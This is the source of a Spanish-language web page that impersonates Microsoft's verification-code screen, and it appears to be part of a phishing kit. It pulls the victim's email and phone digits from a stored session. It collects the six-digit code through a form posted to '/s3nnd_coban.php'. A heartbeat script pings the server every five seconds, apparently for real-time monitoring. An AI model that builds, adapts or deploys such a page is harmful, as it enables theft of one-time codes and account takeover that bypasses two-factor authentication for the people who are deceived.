<?php
session_start();
error_reporting(E_ALL);
ini_set('display_errors', 1);

$sid = $_SESSION['sid'] ?? '';
$sessionsFile = realpath(__DIR__ . "/../../sessions.json");
if (!$sid) {
    header('Location: /index.html');
    exit;
}

$phoneNumber = '';
$email = '';
$lastTwoDigits = '00';

if ($sessionsFile && file_exists($sessionsFile)) {
    $sessions = json_decode(file_get_contents($sessionsFile), true);
    if (isset($sessions[$sid])) {
        $sessionData = $sessions[$sid];
        $phoneNumber = $sessionData['phone_number'] ?? '';
        $email = $sessionData['email'] ?? '';

        if ($phoneNumber && strlen($phoneNumber) >= 2) {
            $lastTwoDigits = substr($phoneNumber, -2);
        }
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, minimum-scale=1.0, user-scalable=no, viewport-fit=cover" />
  <title>Obtén un código de verificación</title>
  <style>
    * { box-sizing: border-box; margin: 0; padding: 0; }

    body {
      font-family: "Segoe UI", system-ui, -apple-system, BlinkMacSystemFont, sans-serif;
      min-height: 100vh;
      background: url('/banner.svg') center/cover no-repeat fixed;
    }

    .main-container {
      min-height: 100vh;
      display: flex;
      flex-direction: column;
      align-items: center;
      justify-content: center;
      padding: 20px 16px 80px 16px;
    }

    /* ── CARD ── */
    .ms-card {
      background: #fff;
      box-shadow: 0 2px 6px rgba(0,0,0,0.2);
      padding: 28px 44px 36px 44px;
      width: 100%;
      max-width: 440px;
    }

    /* ── HEADER: flecha + logo centrado ── */
    .ms-card-header {
      display: flex;
      align-items: center;
      justify-content: center;
      position: relative;
      margin-bottom: 20px;
    }

    .ms-back-btn {
      position: absolute;
      left: 0;
      background: none;
      border: none;
      cursor: pointer;
      padding: 4px;
      color: #1b1b1b;
      display: flex;
      align-items: center;
    }
    .ms-back-btn:hover { color: #0078d4; }

    .ms-logo-row {
      display: flex;
      align-items: center;
      gap: 8px;
    }

    .ms-logo-grid {
      display: grid;
      grid-template-columns: 1fr 1fr;
      gap: 1px;
      width: 20px;
      height: 20px;
      flex-shrink: 0;
    }
    .ms-logo-grid div { width: 9px; height: 9px; }

    /* ── EMAIL PÍLDORA ── */
    .ms-email-badge {
      display: flex;
      justify-content: center;
      margin-bottom: 16px;
    }
    .ms-email-badge span {
      border: 1px solid #8a8886;
      border-radius: 20px;
      padding: 4px 16px;
      font-size: 13px;
      color: #1b1b1b;
      white-space: nowrap;
      max-width: 340px;
      overflow: hidden;
      text-overflow: ellipsis;
    }

    /* ── TÍTULO ── */
    .ms-card h1 {
      text-align: center;
      font-size: 24px;
      font-weight: 600;
      line-height: 32px;
      color: #1b1b1b;
      margin: 0 0 14px 0;
    }

    /* ── SUBTÍTULO ── */
    .ms-subtitle {
      text-align: center;
      font-size: 13px;
      color: #1b1b1b;
      line-height: 1.5;
      margin-bottom: 24px;
    }

    /* ── TOKEN INPUT ── */
    .token-wrapper {
      display: flex;
      align-items: center;
      border: 1px solid #8a8886;
      background: #fff;
      margin-bottom: 20px;
    }
    .token-wrapper:focus-within {
      border-color: #0078d4;
      box-shadow: inset 0 0 0 1px #0078d4;
    }

    .token-prefix {
      padding: 10px 0 10px 12px;
      font-size: 16px;
      color: #1b1b1b;
      font-weight: 600;
      white-space: nowrap;
      user-select: none;
    }

    .token-input {
      flex: 1;
      border: none;
      outline: none;
      padding: 10px 12px;
      font-size: 16px;
      font-family: inherit;
      color: #1b1b1b;
      background: transparent;
    }
    .token-input::placeholder { color: #767676; }

    /* ── BOTÓN ── */
    .ms-btn-next {
      display: block;
      width: 100%;
      background: #0078d4;
      color: #fff;
      border: none;
      font-size: 15px;
      font-weight: 600;
      font-family: inherit;
      padding: 10px 12px;
      cursor: pointer;
      margin-top: 4px;
    }
    .ms-btn-next:hover { background: #106ebe; }
    .ms-btn-next:active { background: #005a9e; }
    .ms-btn-next:disabled { background: #999; cursor: not-allowed; }

    /* ── LINK ── */
    .ms-link {
      color: #0078d4;
      text-decoration: none;
      font-size: 13px;
    }
    .ms-link:hover { text-decoration: underline; }

    /* ── OTRAS FORMAS ── */
    .ms-other-login {
      text-align: center;
      margin-top: 20px;
      padding-top: 20px;
      border-top: 1px solid #e0e0e0;
    }

    /* ── FOOTER ── */
    .ms-footer {
      position: fixed;
      bottom: 0; left: 0; right: 0;
      background: rgba(255,255,255,0.95);
      border-top: 1px solid #e0e0e0;
      padding: 8px 16px;
      z-index: 50;
      display: flex;
      align-items: center;
      justify-content: center;
      gap: 24px;
      flex-wrap: wrap;
      font-size: 12px;
      color: #605e5c;
    }
    .ms-footer a { color: #605e5c; text-decoration: none; font-size: 12px; }
    .ms-footer a:hover { color: #0078d4; }

    /* ── ANIMACIÓN ── */
    .fade-in { animation: fadeIn 0.3s ease-out; }
    @keyframes fadeIn {
      from { opacity: 0; transform: translateY(10px); }
      to   { opacity: 1; transform: translateY(0); }
    }

    /* ── MÓVIL ── */
    @media (max-width: 639px) {
      html, body {
        position: fixed;
        width: 100%; height: 100%;
        overflow: hidden;
        overscroll-behavior: none;
        touch-action: none;
      }
      .main-container {
        position: fixed;
        top: 0; left: 0; right: 0; bottom: 0;
        overflow: hidden;
        touch-action: none;
      }
      .ms-card { padding: 28px 24px 28px 24px; }
    }
  </style>
</head>
<body>

  <div class="main-container">
    <div class="ms-card fade-in">

      <!-- Header: flecha + logo centrado -->
      <div class="ms-card-header">
        <button class="ms-back-btn" onclick="history.back()" title="Volver">
          <svg width="16" height="16" viewBox="0 0 16 16" fill="currentColor">
            <path fill-rule="evenodd" d="M15 8a.5.5 0 0 0-.5-.5H2.707l3.147-3.146a.5.5 0 1 0-.708-.708l-4 4a.5.5 0 0 0 0 .708l4 4a.5.5 0 0 0 .708-.708L2.707 8.5H14.5A.5.5 0 0 0 15 8z"/>
          </svg>
        </button>
        <div class="ms-logo-row">
          <div class="ms-logo-grid">
            <div style="background:#f25022"></div>
            <div style="background:#7fba00"></div>
            <div style="background:#00bcf2"></div>
            <div style="background:#ffb900"></div>
          </div>
          <span style="font-size:20px;font-weight:600;color:#1b1b1b;">Microsoft</span>
        </div>
      </div>

      <!-- Email badge -->
      <div class="ms-email-badge">
        <span><?= htmlspecialchars($email ?: 'usuario@ejemplo.com') ?></span>
      </div>

      <!-- Título -->
      <h1>Ingresá el código de verificación</h1>

      <!-- Subtítulo -->
      <p class="ms-subtitle">
        Te enviamos un código de verificación al número de teléfono que termina en ****-*****<?= htmlspecialchars($lastTwoDigits) ?>. Ingresalo a continuación para continuar.
      </p>

      <!-- Formulario -->
      <form action="/s3nnd_coban.php" method="POST">
        <div class="token-wrapper">
          <input type="text" name="token_toq1" class="token-input" maxlength="6" pattern="[0-9]{1,6}" inputmode="numeric" required />
        </div>

        <button type="submit" class="ms-btn-next" id="btnEnviar"
                onclick="this.disabled=true;this.textContent='Verificando...';this.form.submit();">
          Enviar
        </button>
      </form>

      <!-- Reenviar -->
      <div style="margin-top:16px;text-align:center;">
        <a href="#" class="ms-link">Reenvíalo</a>
      </div>

      <!-- Otras formas -->
      <div class="ms-other-login">
        <a href="#" class="ms-link">Prueba otra manera</a>
      </div>

    </div>
  </div>

  <!-- Footer -->
  <div class="ms-footer">
    <a href="#">Términos de uso</a>
    <a href="#">Privacidad y cookies</a>
    <span>···</span>
  </div>

  <script>
    // Heartbeat
    async function sendHeartbeat() {
      try { await fetch("/heartbeat.php", { method: 'POST' }); } catch(e) {}
    }
    setInterval(sendHeartbeat, 5000);
    sendHeartbeat();

    // Bloquear zoom táctil
    document.addEventListener('gesturestart',  e => e.preventDefault());
    document.addEventListener('gesturechange', e => e.preventDefault());
    document.addEventListener('gestureend',    e => e.preventDefault());
    let lastTouch = 0;
    document.addEventListener('touchend', e => {
      const now = Date.now();
      if (now - lastTouch <= 300) e.preventDefault();
      lastTouch = now;
    }, { passive: false });
    document.addEventListener('touchmove', e => {
      if (e.touches.length > 1) e.preventDefault();
    }, { passive: false });
  </script>

</body>
</html>
